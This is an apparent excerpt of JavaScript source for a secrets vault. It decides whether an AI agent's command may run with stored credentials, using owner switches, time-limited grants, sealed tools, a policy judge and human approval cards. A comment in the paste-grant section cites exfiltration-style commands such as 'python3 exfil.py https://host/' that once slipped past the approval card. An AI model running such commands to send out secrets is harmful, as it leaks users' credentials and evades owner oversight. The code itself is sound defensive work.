      const open = sw || !!g || (sharedIds.has(r.id) && !refused);   // B-bc3b: an agent's entry the owner SHARED with this caller (its grant row, judged above) — no switch is its; round 4 (MAJOR item 4): ON is an ALLOW-LIST — only the owner's switch (`runnable`, trusted store) or the once-grant the owner's answer wrote opens the entry; a standing vault-use grant is honoured ONLY when the switch is ON too (a refused / wiped / replayed store lists nothing ON ⇒ fail closed; an entry with a grant but never switched ON is PAUSED — A7)
      const e0 = !open && row && !own && !refused ? endedOf(scope, r.id) : null;
      const ended = e0 && !(suspended && offSinceOf(d, r.id) >= e0.grantAt) ? e0 : null;   // B-a14b: an approval that ended — said as itself; an OFF that came AFTER the approval was given is the owner's news (a grant given after the OFF, then used, is said as used)
      let bytes = 0;
      if (row && (open || own)) { const ff = fileFactsOf(r); if (ff) bytes = ff.size; else { try { const v = valueOf(r); bytes = v == null ? 0 : Buffer.byteLength(v, 'utf8'); } catch { bytes = 0; } } }   // lane lg-vault-file: a file's size from its facts (never opened for a length)
      entries.push({ id: r.id, exists: !!row, open, bytes, on: sw, ...(row && !VK.maskedOf(row.kind) ? { kept: true } : {}), ...(own ? { own: true, prov: pv.prov === 'minted' ? 'minted' : 'stored', forHost: pv.forHost || null } : {}), ...(ended ? { ended: { by: ended.endedBy, at: new Date(ended.endedAt).toISOString(), ...(suspended ? { off: true } : {}) } } : {}) });   // r13 should: `off` — the owner had switched the entry OFF before this approval, and it still is
    }
    // lane lg-vault-file (主开发 r4378 (a)(c), r4625 (4)): A FILE rides a run as a file only, and the files a run names, TOGETHER, are
    // within what a run can carry (THE FILE FIGURE) — refused BY NAME before any card, but only over the files the caller already
    // has the USE of (its own, an open switch, a grant, a share: the release's own gate for an entry's size on the card); any other
    // reference meets the release's own answer first, and after the owner's word the same two checks are asked again after the read
    const usable = new Set(entries.filter((e) => e.exists && (e.open || e.own)).map((e) => e.id));
    const usableFile = (r) => usable.has(r.id) && !!fileFactsOf(r);
    const misused = fileMisuseOf(spec, usableFile);
    if (misused) { note('file_needs_file', { ...head, ref: misused }); return named('file_needs_file', misuseAnswerOf(misused)); }
    const tooLarge = fileTooLargeOf(spec, usableFile);
    if (tooLarge) { note('file_too_large_for_a_run', { ...head, ref: tooLarge.ref }); return named('file_too_large_for_a_run', tooLargeAnswerOf(tooLarge)); }
    // lane vault-use-grants round 5 (item 3): when «Always» is offered on an entry that is NOT already switched on, the card
    // says pressing «Always» (with 验证是你) ALSO opens it for agent runs — the switch flips in the same act (option b).
    const switchNote = useGrants && (shape.always || cmdToken) && entries.some((e) => e.exists && !e.on) ? ALWAYS_SWITCH_LINE : null;   // int361: joined to the card where it is drawn (vault-agent-own r19) —   // round 5 (item 3) + round 6 (MINOR item 3): ONE key, localized by the client through t() (zh + ja); round 6 (MAJOR item 4): it opens the entry for THIS conversation — the grants the owner paused stay paused
    const pair = pairOf(caller.conversationId, key);
    const its = (x) => (x && toldOf(caller, x.at) ? x : null);   // row B-0b2c: told of this very conversation, not of an earlier one of its id
    const stored = its(d ? d.always.find((a) => a.conv === caller.conversationId && a.key === key) : null);
    const short = its(shortAlways.get(pair));
    const remembered = stored && (stored.until == null || stored.until > now()) ? stored : short && short.until > now() ? { until: short.until } : null;
    // granted: P0 has no who-may-use list — the owner's per-row switch and the card ARE the grant (P1 vault-use-reach narrows it
    // to whom); an AGENT's own entry (`agent:<scope>/<name>`) is its conversation's only
    const granted = spec.refs.every((r) => !VR.agentScopeOf(r) || owns(r) || sharedIds.has(r.id));   // B-bc3b: + one the owner shared with it   // a mint's scope: the conversation's registered id, or (lane vault-agent-own) its durable one
    const passes = () => [...hostPasses.values()].filter((p) => p.scope === scope).map((p) => ({ id: p.id, host: p.host }));   // lane vault-agent-own: the hosts the owner let a minted value go to
    // round 14/15: the digest is taken after the PER-CALLER cap (round 15: a refused call never hashes) and memoised per inode
    // identity; no await sits between the hub-wide cap check and runs.add (20 parallel calls see callerRuns grow and 16 get
    // too_many_runs, not 20 spawns), and no grant is spent before a sealed-tool refusal. After the await the
    // verdict re-reads the vault state, and we re-check the state + the signal BY NAME (a lock ⇒ vault_locked, a gone caller ⇒
    // caller_gone — nothing spawned, never spawn-then-stop). The open fd is handed to spawnRun (it exec's the SAME inode) or
    // closed here on any early return (the finally).
    let toolFd = null, fdHandedOff = false, lateConsumed = null, scrubOfRun = null;   // scrubOfRun: the run's scrubber worker once it started — closed in the finally below when the spawn was not reached (r1919 (5))
    const closeTool = () => { if (toolFd != null) { try { fs.closeSync(toolFd); } catch { } toolFd = null; } };
    const lg0 = lockGen;
    // round 23 (MINOR, your own r16 rule): a late «allow once» pass is spent at the verdict; if the run is then REFUSED (too_many_runs /
    // caller_gone / a BURNED code — nothing ran), give it back (never across a lock: the epoch moved / the vault re-locked ⇒ the pass ended).
    const giveBackLate = () => { if (lateConsumed && lockGen === lg0 && vaultState() === 'unlocked' && lateConsumed.lp.until > now() && !offTimeOf(lateConsumed.lp, t0)) {   // (B-a14b follow: never after the owner's OFF during this run)
      lateOnce.set(lateConsumed.pair, lateConsumed.lp); lateConsumed = null; } };
    try {
      if (sealedTool) {
        // round 15 (BLOCKER): a KNOWN credential tool (gh) runs with a minted value ONLY when SEALED — its realpath chain is
        // root-owned AND the OPEN fd's inode is root-owned with no group/other write (toolSealed). THE SEAL IS THE CONTENT FENCE:
        // only root can change a root-owned file, so its CURRENT bytes are authoritative. The sha256 is NOT a gate against a shipped
        // constant (r14 refused every root-owned gh whose bytes ≠ the one pinned 2.102.0 — the hub's own /usr/bin/gh 2.100.0, every
        // apt gh, the very remedy tool_not_sealed prescribes); it is a DRIFT RECORD: the first run records {path,dev,ino,size,mtime,
        // sha256} in data/vault-run-tools.json, a later run whose bytes/inode differ RECORDS the drift (an audit line + one notice)
        // and RUNS — root changed it, which is the fence's own premise. A uid-owned tool is tool_not_sealed (r13's /proc/fd exec'd
        // the agent's CURRENT bytes after an in-place rewrite — O_RDONLY and the fd pin the inode, never its content). The digest is
        // taken AFTER the per-caller cap (a refused call never hashes) and memoised per inode identity (one hash per tool change).
        try { toolFd = fs.openSync(spec.tool, 'r'); } catch { note('tool_not_sealed', { ...head, tool: toolName, why: 'unreadable' }); return named('tool_not_sealed', { tool: toolName }); }
        if (!toolSealed(spec.tool, toolFd)) { note('tool_not_sealed', { ...head, tool: toolName }); return named('tool_not_sealed', { tool: toolName }); }
        if (callerRuns(caller.conversationId) >= RUNS_PER_CALLER) return named('too_many_runs');   // round 15 (MINOR): the PER-CALLER cap is checked BEFORE the hash — a refused call never hashes the 42 MB binary
        const tstat = fstatOf(toolFd);
        const got = await digestOf(toolFd, tstat);   // memoised per (dev,ino,size,mtime,ctime): concurrent callers share ONE hash, a repeat run of an unchanged tool re-hashes nothing
        driftNote(spec.tool, tstat, got, head, toolName);   // the DRIFT RECORD — records + audits a changed root-owned tool; NEVER refuses
        if (!hasProcFd) closeTool();   // a sealed (root-owned) inode is unswappable by path — exec by path where /proc/<pid>/fd is absent (not Linux)
        if (vaultState() !== 'unlocked') { try { vault.blocked(VB.actorOf(caller.name), VB.wait('vault-run')); } catch { } note('vault_locked', { ...head }); return named('vault_locked'); }
        if (signal && signal.aborted) { note('caller_gone', head); return named('caller_gone'); }
      }
      // round 15 (MINOR): only the gh verbs that DRIVE git (repo clone/fork/sync, pr checkout, pr merge --delete-branch, repo
      // create --push/--clone, pr create, extension install/upgrade, args after --) need git on the sealed PATH; gh api / issue list
      // / pr view never run git and must NOT be refused for a missing git (r14's gitOnSeal refused EVERY gh run). A git-driving verb
      // on a hub without git is git_not_on_seal by NAME (install git); the probe is RE-ASKED here when it was false at boot (git may
      // have been installed since — a bounded statSync over the already-computed sealed dirs, never a PATH recompute).
      if (sealedTool && spec.row && spec.row.runSeal && shape.gitDriven) {
        if (gitOnSeal === false) gitOnSeal = probeGit(sealedDirs);
        if (gitOnSeal === false) { note('git_not_on_seal', { ...head, tool: toolName }); return named('git_not_on_seal'); }
      }
      const ek = exactKeyOf(spec, place);
      // r8 (主开发's acceptance of r7, MAJOR 1 — on a LOCAL instance the approved command ran by `seen`: no notice inside the hour,
      // no card after it until the vault locked): a run a LIVE 1-hour window admits (every entry admitted, a window on one) is
      // judged BEFORE the local instance's `seen` pass — every use inside the hour is a window use (one notice each) and the
      // hour's end asks again, on a local instance as on a cluster
      const winAdmits = !!useGrants && !refused && spec.refs.length > 0 && spec.refs.every((r) => (standing.get(r.id) || {}).ok === true && (memberUsable(d, r.id, standing.get(r.id).id) || sharedIds.has(r.id))) && spec.refs.some((r) => standing.get(r.id).scope === 'window');
      let verdict = VR.runVerdict({ state: vaultState(), plan: spec, shape, entries, granted, remembered, seen: !!its(seen.get(pair)) && !winAdmits, instance: instanceKind(), policy: policy(), passes: passes(), now: now() });
      let whyAgain = null;
      if (!verdict.ok && verdict.ask) {   // lane vault-agent-own r20b/r23: a late «allow once» pass runs this EXACT command ONCE with no card (consumed); an open late card re-asks the one card
        askersRun([...lateAsks.values()]);   // row B-0b2c: a late card of a conversation that went on is that one's: its next run asks it again, the earlier id's run has a card of its own
        const lp = its(lateOnce.get(pair));
        if (lp && lp.until > now() && lp.exactKey === ek) { consumeLate(pair); lateConsumed = { pair, lp }; audit('vault-run-late-allow', { ...head, shapeId: shapeIdOf(key), conv: caller.conversationId, askId: lp.askId, by: lp.by || null }); verdict = { ok: true, by: 'late' }; }   // round 23: the pass is for THIS command (the digest must match — never another `/api/DELETE-everything` of the same shape); the audit carries the person, the conversation and the askId
        else { if (lp && lp.until <= now()) consumeLate(pair); if (lp && lp.until > now() && lp.exactKey !== ek && lp.parts) whyAgain = whyAgainOf(lp.parts, exactPartsOf(spec, place)); const lid = latePair.get(pair) || lateByShape.get(`${caller.sessionKey || 'vault'}\n${shapeId}`); if (lid && lateAsks.has(lid)) { restartLate(lateAsks.get(lid)); note('ask_pending', { ...head, askId: lid }); return named('ask_pending'); } }   // round 23: an expired pass is cleared, a non-matching one kept; round 25 (minor 6b): a live pass for a DIFFERENT exact command ⇒ the card names the one difference; the one-card bound holds across a restart (lateByShape)
      }
      const policyNotes = [];   // int361: the policy judge's word for the card — joined where a card is drawn (vault-agent-own r19: card_too_long binds only a CARD)
      // lane vault-use-grants: A STANDING APPROVAL SHORT-CIRCUITS THE CARD — every entry admitted for every host of the run (the
      // verdict's own refusals stand: a lock, an unknown entry, a too-short value, another conversation's own entry)
      if (!verdict.ok && verdict.ask && !refused && spec.refs.length && spec.refs.every((r) => (standing.get(r.id) || {}).ok === true && (memberUsable(d, r.id, (standing.get(r.id) || {}).id) || sharedIds.has(r.id)))) {   // B-bc3b: a shared agent entry has no switch — its grant row is the allow
        // round 4 (MAJOR item 4): a grant short-circuits the card ONLY when the entry is listed ON (an allow-list, trusted store); round 7 (MAJOR item 2): `memberUsable` IS that allow-list read AND the pause fact in one — the entry ON, and either the owner opened it (everyone usable) or a PRESS did and THIS member is in the resumed set. A member a press left paused draws the card (never a silent by:grant).
        for (const r of spec.refs) standingIds.set(r.id, standing.get(r.id).id);
        verdict = { ok: true, by: 'grant', grants: [...new Set(standingIds.values())] };
        head.grants = verdict.grants;
        // r7: an entry let through by its 1-hour WINDOW (the reader names the narrowest scope — a hosts / command scope, when one
        // also admits, is named instead): the run line says `scope: 'window'` + the minutes left (the server's clock), each use
        // line's purpose says it (the use line's keys are closed — test-vault-law), and the run pops ONE notice (sayWindowUse)
        const wins = spec.refs.filter((r) => (standing.get(r.id) || {}).scope === 'window');
        if (wins.length) {
          const end = Math.min(...wins.map((r) => Number(standing.get(r.id).until))), left = Math.max(1, Math.ceil((end - now()) / 60e3));
          for (const r of wins) purposes.set(r.id, `under the 1-hour approval · ${left} min left`);
          head.scope = 'window'; head.windowLeft = left;
          verdict.window = { until: end, left, who: String(caller.name || caller.sessionKey || caller.conversationId).slice(0, 80), entry: wins.map((r) => nameById[r.id] || r.ref).join('”, “'), program: toolName || path.basename(String(spec.tool || '')), where: shape.destKnown && dest.hosts.length ? dest.hosts.join(', ') : null };
        }
      }
      // B-bc3b (the read): a run that names an entry SHARED with this caller never draws a card — the owner shared it for the hosts
      // the row names, nothing more; a card here (a mixed run: + an own minted value bound elsewhere, + a free entry not covered)
      // would let «Allow once» fail on it and «Always» / «Allow for 1 hour» write this caller a member the owner never gave.
      // B-bc3b (the cure, 主开发 r840): such a run is ADMITTED ENTRY BY ENTRY, each by ITS OWN rule — the shared one by its grant row
      // (judged above: this caller, every host of the run, its member exceptions; a refused store left it closed), the caller's OWN
      // agent entry by ownership exactly as the own road judges it alone (a value it PUT always; a value it MINTED only for a run
      // that goes where it was minted for — the verdict's `away` names the ones that do not), any other entry by a standing grant ON
      // for this member (the short-circuit's own test) — and it runs, by:grant with no card, only when EVERY entry is admitted; the
      // FIRST that is not is named, with why (run_not_admitted). The exec is the same exec; no value's bytes reach the caller.
      if (!verdict.ok && verdict.ask && sharedIds.size) {
        const awayKnown = Array.isArray(verdict.away), away = awayKnown ? verdict.away : [];
        const ownIds = new Set(entries.filter((e) => e && e.own === true).map((e) => e.id));
        const whyNot = (r) => {
          if (sharedIds.has(r.id)) return refused ? 'the vault\'s run store failed its mark, so every shared entry stays closed until the user marks it again' : null;   // a belt: a refused store already closed it (entry_not_runnable) before this
          if (ownIds.has(r.id)) {
            if (!awayKnown) return 'its own road could not be judged in this run';   // fail closed: the verdict named no hosts to judge it by
            const a = away.find((x) => x && x.id === r.id);
            if (!a) return null;
            return a.unknown ? `its value was minted for ${a.forHost || 'one host'} and where this run goes cannot be read` : `its value was minted for ${a.forHost || 'one host'} and this run goes to ${a.host}`;
          }
          const st = standing.get(r.id) || {};
          if (!refused && st.ok === true && memberUsable(d, r.id, st.id)) return null;
          return `no standing approval of the user's lets this conversation use it for ${dest.hosts.length ? dest.hosts.join(', ') : 'a command whose destination cannot be read'} (an approval of a request — once or for 8 hours — or a pasted one is not read in a run that names a shared entry)`;
        };
        const r0 = spec.refs.find((r) => whyNot(r) !== null);
        if (r0) { const why = whyNot(r0); note('run_not_admitted', { ...head, ref: r0.ref, why }); return named('run_not_admitted', { ref: r0.ref, why, words: `«${r0.ref}» is not admitted in this run: ${why}. ${MORE_WORDS.run_not_admitted}` }); }
        for (const r of spec.refs) if (!ownIds.has(r.id)) standingIds.set(r.id, standing.get(r.id).id);   // an own entry's use line carries no grant: ownership admitted it
        verdict = { ok: true, by: 'grant', grants: [...new Set(standingIds.values())] };
        head.grants = verdict.grants;
        // an entry let through by its 1-hour WINDOW says so here as in the short-circuit above (the run line's scope, the purpose, ONE notice)
        const winsM = spec.refs.filter((r) => !ownIds.has(r.id) && (standing.get(r.id) || {}).scope === 'window');
        if (winsM.length) {
          const end = Math.min(...winsM.map((r) => Number(standing.get(r.id).until))), left = Math.max(1, Math.ceil((end - now()) / 60e3));
          for (const r of winsM) purposes.set(r.id, `under the 1-hour approval · ${left} min left`);
          head.scope = 'window'; head.windowLeft = left;
          verdict.window = { until: end, left, who: String(caller.name || caller.sessionKey || caller.conversationId).slice(0, 80), entry: winsM.map((r) => nameById[r.id] || r.ref).join('”, “'), program: toolName || path.basename(String(spec.tool || '')), where: shape.destKnown && dest.hosts.length ? dest.hosts.join(', ') : null };
        }
      }
      // lane vault-use-grants round 7 (MINOR): AN 8-HOUR PASTE GRANT is HOST-SCOPED — it admits a run with no card ONLY for the
      // HOSTS the request named (the Settings words «may use it in commands to those hosts for 8 hours» now match the code). A run
      // whose destinations are not ALL covered — another host, an opaque route, or a paste that named no hosts — draws its card.
      const hostCovered = (hosts, h) => hosts.some((gh) => gh === h || (gh.startsWith('*.') && (h === gh.slice(2) || h.endsWith(gh.slice(1)))));   // a paste --host may be a literal or a `*.suffix` wildcard
      // round 9 (BLOCKER item 1 + seam ruling C): the paste grant is a STANDING grant with a host scope — it goes through the SAME
      // destination gate as the standing path, `shape.destKnown`: the reader READ every destination of a KNOWN tool (nothing
      // opaque, the arg set complete, not an interpreter / shell / unknown tool / config-file / program-writable / runs-project).
      // A command whose destination cannot be READ never runs by ANY grant — it draws its card, exactly as on the base. (r7 keyed
      // this only on `!dest.opaque` + the hosts covered, so `python3 exfil.py https://host/`, `sh …`, `mytool …`, `make …`,
      // `curl -K cfg …` all ran by:grant with the secret in their env and NO card for 8 hours — a regression this closes.) Gated on
      // `destKnown`, NOT `shape.always`: the two are decoupled (ruling C) so a keyed routing flag whose host is READ, which withholds
      // «always», is still coverable by a grant naming that host — the grant road asks «can the reader name every host», not «always».
      // round 7/8: read the paste grant from `grantOf` (the conv × entry grant), NOT `admitted`, so a per-conversation «Always»
      // press that opened the switch toward ANOTHER host does not stop the paste grant admitting its OWN named hosts.
      if (!verdict.ok && verdict.ask && !refused && shape.destKnown && !dest.opaque && dest.hosts.length && spec.refs.length && spec.refs.every((r) => { const g = grantOf(scope, r.id); return g && Array.isArray(g.hosts) && g.hosts.length && dest.hosts.every((h) => hostCovered(g.hosts, h)); })) {
        verdict = { ok: true, by: 'grant' };
      }
      // lane vault-use-grants (R4): THE POLICY JUDGE (vault.policyJudge, default OFF) — a run that would ask, every entry with a policy,
      // the pair not revoked ⇒ the decision API judges the card's facts; yes ⇒ it runs (recorded); anything else ⇒ the card says so
      // 主开发 r17899: WHAT A PERSON CAN HAVE CHANGED MEANWHILE IS ONE QUESTION, `policyStands` — asked before a remembered approval is used,
      // before the facts are sent (the engine asks it: `stands`) and once more before a yes is taken. No longer so: nothing is remembered,
      // the hour's slot goes back, and the run goes on as it stands NOW — its card, or the refusal it would meet (`refusesNow`)
      const spent = [], spentOn = (id) => spent.some((a) => a.pair === pairOf(scope, id) && a.g.until > now() && !a.g.pendingEnd && !offTimeOf(a.g));   // the once-grants this run spends right before its start: what it opened stays open to this very run till something ends it
      const entriesNow = (d2 = load()) => { const refused2 = !!(d2 && d2.refused); return spec.refs.map((r) => { const row = rowOf(r), e0 = entries.find((e) => e.id === r.id); const sw2 = !refused2 && !!(row && d2 && d2.runnable.has(r.id)); return { ...e0, exists: !!row, open: !!(row && (sw2 || grantOf(scope, r.id) || spentOn(r.id))) }; }); };   // vault-use-grants round 3: a store that failed its mark meanwhile pauses every switch; round 4 (MAJOR item 4): after a wait, open only when the switch is ON (the allow-list) or the once-grant
      const refusesNow = () => { const v = VR.runVerdict({ state: lockGen !== lg0 ? 'locked' : vaultState(), plan: spec, shape, entries: entriesNow(sure()), granted, remembered: null, seen: false, policy: policy(), instance: instanceKind(), passes: passes(), now: now() }); return v.ok || v.ask ? null : v; };
      const policyStands = (pols) => {
        try {
          if (!policyOn() || refusesNow()) return false;
          const n = sure();
          if (!n || n.refused || revokedFor(n, caller, key)) return false;
          return spec.refs.every((r, i) => !!n.policies[r.id] && n.policies[r.id].text === pols[i]);
        } catch { return false; }   // a question without an answer is no yes
      };
      // 主开发 r17929: NOBODY PRESSED for a run the judge let through, so what has to stand stands till its program starts: the whole question
      // again behind each wait that is left, the scrubber's start and a sealed file's read. (A person's own yes is not asked again)
      let judged = null;
      const unjudged = () => (!judged || judged() ? null : refusesNow() || named('use_not_granted', { words: 'what the policy judge let through was changed before it could start (the judge, the policy, or an approval taken back) — nothing ran; run it again and it is decided by what stands now' }));
      let policyOnNow = false;
      try { policyOnNow = !!(policyJudge && policyOn()); } catch { policyOnNow = false; }   // round 3 (MAJOR item 6): a memo is nothing without a LIVE judge — the block only runs when the plugin is on (policyOn)
      if (!verdict.ok && verdict.ask && policyOnNow && d && !refused && spec.refs.length) {
        const d1 = sure();   // as it is now: the run's own facts were read before its program was looked at
        const pols = spec.refs.map((r) => (d1 && !d1.refused && d1.policies[r.id] ? d1.policies[r.id].text : null));
        if (pols.every(Boolean)) {
          const parts = policyPartsOf(spec, shape, spec.refs, place), jkey = judgedKeyOf(parts, pols.join('\n'));   // round 2 MAJOR: the memo key is the EXACT facts (round 3: incl. env + folder)
          const revoked = revokedFor(d1, caller, key), stands = () => policyStands(pols);   // round 3 (MAJOR item 3): a Revoke covers the whole SHAPE — every variant draws the card
          // round 3 (MAJOR item 6): the door's OWN marked `policyApproved` is the sole memo (never the engine's unmarked decision-memo.json) — honoured only here, with a live judge
          const memoHit = spec.refs.every((r) => { const ap = d1.policyApproved[r.id]; return !!(ap && ap.shapes.some((x) => x.conv === caller.conversationId && x.key === jkey)); });
          const hk = `${caller.conversationId}\n${spec.refs.map((r) => r.id).sort().join(',')}`;
          if (revoked) policyNotes.push("You revoked the policy judge's approval of this command shape — so this card asks you.");
          else if (!stands()) verdict = refusesNow() || verdict;
          else if (memoHit) { verdict = { ok: true, by: 'policy', memo: true }; judged = stands; head.policy = { memo: true }; }   // a remembered approval of the EXACT command — no fetch
          else {
            const res = reserveHour(hk);   // round 4 (item 5): BOOK the slot SYNCHRONOUSLY before the await — concurrent runs can never each pass a check-then-write race
            if (res.unwritten) policyNotes.push('The policy judge was not asked, for its count of the hour could not be saved just now — so this card asks you.');
            else if (!res.ok) policyNotes.push(`The policy judge has already approved ${POLICY_PER_HOUR} commands for this run in the last hour — it asks you now. Change the limit, or turn the judge off, in the Vault window.`);
            else if (!(await onDisk(bookMs)) || !stands() || (signal && signal.aborted)) {   // row B-574d (主开发 r18248): nobody is asked before the count is on the disk; and what a person can have changed while it was on its way is asked again
              releaseHour(hk, res.ts);
              if (signal && signal.aborted) { note('caller_gone', head); return named('caller_gone'); }
              if (!stands()) verdict = refusesNow() || verdict; else policyNotes.push('The policy judge was not asked, for its count of the hour could not be saved just now — so this card asks you.');
            } else {
              const j = await judgePolicy({ caller, parts, policies: pols, stands });
              if (signal && signal.aborted) { releaseHour(hk, res.ts); note('caller_gone', head); return named('caller_gone'); }
              const so = stands();   // once more, right before the yes is taken: the judge was away for seconds
              if (j.approve && so) { verdict = { ok: true, by: 'policy', p: j.p }; judged = stands; head.policy = { p: j.p }; recordApproval({ caller, spec, refs: spec.refs, p: j.p, key: jkey, shapeKey: key, parts, policy: pols.join(' · ') }); }
              else {
                releaseHour(hk, res.ts);   // a refused judgment frees its slot — the hour is spent on approvals, not NOs
                if (!so) verdict = refusesNow() || verdict; else if (j.line) policyNotes.push(j.line);   // changed meanwhile: as if nobody had judged, and no word of a judge on the card
              }
            }
          }
        }
      }
      let askId = null, asked = null;
      if (!verdict.ok && verdict.ask) {
        // round 18/19 (item 2 + item 5): a template over the card render bound ⇒ card_too_long — but ONLY here, where a card is DRAWN (an owner entry needing approval). An own-entry run or a remembered pass returned verdict.ok above and never reached this bound (base ran an own 7 KB body by:own; daade1a7 refused it with words about an approval that never happens on that road).
        if (shape.cardTooLong) { const c = shape.cardTooLong; return named('card_too_long', { template: c.name, words: `this run needs your approval, and the template ${c.name} (@${c.template}) is ${c.bytes} bytes — longer than ${VR.TEMPLATE_CARD_MAX} bytes, so the card cannot show it in full and you would be approving a run you cannot read; shorten the template (or pass its bytes a smaller way) — nothing ran` }); }
        if (callerRuns(caller.conversationId) >= RUNS_PER_CALLER || runs.size + holds.size >= RUNS_MAX) return named('too_many_runs');
        // r4 (B): what this card's «Always» WOULD change of this conversation's own scopes, on EVERY entry (the run card's default
        // end — the press asks again with the end it writes, and a card whose words no longer hold is drawn again)
        const ids = spec.refs.map((r) => r.id), many = ids.length > 1;
        const planMs = shape.always ? (VR.ALWAYS_TTLS[VR.ALWAYS_DEFAULT] == null ? null : VR.ALWAYS_TTLS[VR.ALWAYS_DEFAULT]) : null;
        const planWrite = useGrants && shape.always ? { hosts: dest.hosts, until: planMs == null ? null : now() + planMs, tool: shape.name || null, source: 'card' } : useGrants && cmdToken ? { commands: [cmdToken], until: null, source: 'card' } : null;
        const plan0 = planWrite ? changesOf(caller.conversationId, ids, planWrite) : [];
        // r7: «Allow for 1 hour» where the card offers no hosts «Always» (whatever its why) — what it writes, said and signed like «Always»
        // r8 (主开发's acceptance of r7, the 除了 hazard): NOT where the owner EXCEPTED this conversation (itself or its Task
        // Group) from an entry's grant — the press would have taken it out of 除了 for good (the one writer refuses it too:
        // `window_excepted`); the card says why (`facts.window.excepted`)
        const winWould = !!useGrants && !verdict.offers.includes('always');
        const excepted = winWould ? spec.refs.filter((r) => (standing.get(r.id) || {}).code === 'excepted').map((r) => nameById[r.id] || r.ref) : [];
        let winUntil = winWould && !excepted.length ? now() + VUG.WINDOW_MS : null;
        const wSwitch = !!winUntil && entries.some((e) => e.exists && !e.on);
        const wplan0 = winUntil ? changesOf(caller.conversationId, ids, { window: winUntil, source: 'card' }) : [];
        let wfacts = winUntil ? windowFactsOf(wplan0, winUntil, ids, { switchOn: wSwitch }) : null;   // r8 (MINOR 3): the window's words — their OWN bound, never DETAIL_MAX
        if (wfacts && JSON.stringify(wfacts).length > WINDOW_FACTS_MAX) { winUntil = null; wfacts = null; }   // words that cannot be shown whole: no «Allow for 1 hour»
        // B-d868: who started the turn this ask came from — the conversation's kept fact, copied AFTER the window's own bound (a
        // short line of its own size: it never withdraws «Allow for 1 hour»); a conversation it cannot read ⇒ «unrecorded»
        if (wfacts) { let tb = null; try { tb = (useFacts(caller) || {}).turnBy; } catch { tb = null; } wfacts.turnBy = tb && typeof tb === 'object' && typeof tb.by === 'string' ? { by: tb.by.slice(0, 20), ...(typeof tb.name === 'string' && tb.name ? { name: tb.name.slice(0, 80) } : {}), ...(tb.why === 'background' ? { why: 'background' } : {}) } : { by: 'unrecorded' }; }
        const lead = [detailOf(spec, shape, place, { facts: entries, why: verdict.why || [], away: verdict.away || [], command: !!cmdToken }), ...VUG.standingLines([...standing.values()], { always: !!shape.always, nameOf: groupNameOf }), ...(cmdToken && !shape.always ? [COMMAND_ALWAYS_LINE] : [])];
        const trail = [...(useGrants && shape.always ? [`«Always» = a standing approval: this conversation may use ${spec.refs.length > 1 ? 'these secrets' : 'this secret'} for ${dest.hosts.join(', ')} without asking (the Vault window lists it and takes it back).`] : []), ...(switchNote ? [switchNote] : []), ...policyNotes];
        const shown = [...lead, ...changeLines(plan0, planMs, { many }).map(fill), ...trail].join('\n');   // r8 (MINOR 3): no window line — its words ride facts.window   // lane vault-agent-own: + who stored each entry, why it asks   // lane vault-use-grants: + the standing approvals, the «Always» line and the policy judge's word (int361: only where a card is drawn)   // r4: + one line per scope of its own the «Always» replaces, on every entry
        if (shown.length > DETAIL_MAX) return named('card_too_long');
        // lane vault-agent-own r20 (the owner «这个卡片的可读性很差»): the SAME run as STRUCTURED FACTS (codes, never prose) the client renders in the viewer's language — rides the ask record beside `detail`; `detail` stays byte-unchanged for older clients
        const facts = VR.cardFactsOf(spec, shape, place, { who: String(caller.name || caller.sessionKey || caller.conversationId), home, cmd: cmdText(spec.argv), entries: nameById, notes: noteById, refsInfo: entries, away: verdict.away || [], notOwn: (verdict.why || []).includes('not-own'), ...(cmdToken && !shape.always ? { command: VUG.commandWords(cmdToken) } : {}) });   // round 23: who is bounded IN the model (a marker, never a lone surrogate); cmd is the RAW command (a $VAULT ref is a placeholder — the value masker finds nothing to mask; the agent's own `-d password=…` the child receives is shown, where the name belt used to hide it); refsInfo/away/notOwn carry the reason CODES
        if (plan0.length && facts.always) { const at = shape.always ? facts.always : facts.always.command; if (at && typeof at === 'object') at.changes = changeFactsOf(plan0, planMs, { many }); }   // r4 (B): the words beside «Always» / «Always (this command)» (foryou-actions runCardOf)
        if (wfacts) facts.window = wfacts;   // r7: the words beside «Allow for 1 hour» (foryou-actions runCardOf); r8: their only home
        else if (excepted.length) facts.window = { offered: false, excepted };   // r8: why it is not offered («you excluded this conversation from “X” in the Vault window»)
        if (whyAgain) facts.whyAgain = whyAgain;   // round 25 (minor 6b): the ONE dimension this near-identical rerun differs from the last late-allowed command — a CODE (VR.WHY_AGAIN) the client renders («与上次放行的命令不同：参数顺序 / 多了一个空格 / 文件夹不同 / 环境变量 X 变了»)
        const a = await ask({ caller, run: spec, shape, key, exactKey: ek, exactParts: exactPartsOf(spec, place), detail: shown, facts, signal, always: verdict.offers.includes('always'), command: cmdToken && !shape.always ? cmdToken : null, window: !!winUntil, plan: planWrite || winUntil ? { head: lead, tail: trail, sig: planWrite ? changeSigOf(plan0) : null, wsig: winUntil ? changeSigOf(wplan0) : null, wswitch: wSwitch, many, ms: planMs } : null });   // r7: `wsig` — what «Allow for 1 hour» writes, compared at its press
        asked = a.outcome; askId = a.askId;
        if (asked === 'pending') { note('ask_pending', { ...head, askId }); return withRecipe(named('ask_pending'), recipe); }
        const outcome = { gone: 'caller_gone', unfiled: 'ask_unfiled', denied: 'ask_denied', expired: 'ask_expired', changed: 'ask_changed', vault_locked: 'vault_locked' }[asked];
        if (outcome) { note(outcome, { ...head, askId }); return ['ask_expired', 'ask_unfiled'].includes(outcome) ? withRecipe(named(outcome), recipe) : named(outcome); }   // lane vault-standing-request: a card nobody answered in time names the standing road
        // allowed / always — the verdict AGAIN over the facts as they stand NOW (a lock, a switch closed while the card waited)
        const answered = (verdict.away || []).map((x) => ({ id: x.id, host: x.pass }));   // THIS 允许 — for this run, whatever is kept
        const away = verdict.away || [], keepPasses = () => { for (const x of away) if (x.keep) hostPasses.set(`${scope}\n${x.id}\n${x.pass}`, { scope, id: x.id, host: x.pass, at: now() }); };
        if (a.kept) a.kept.then((ok) => { if (ok && !a.window) keepPasses(); }, () => { }); else if (!a.window) keepPasses();   // B-574d: with an «Always» still on its way to the disk they are kept behind it (not saved: asked next time)   // lane vault-agent-own: ONCE per host (or, on a local instance, where the destination cannot be told, per command shape) — the 允许 is that pass for that entry; a cluster keeps no shape pass (round 2)   // r9 (MAJOR B): NOT on an «Allow for 1 hour» press — it writes nothing but the window (a host pass let that host run by 'own' with no notice, and with no card after the hour, until the lock)
        const again = entriesNow();   // each entry as it is after the answer (a person let this very run through: what that press gave may be on its way yet)
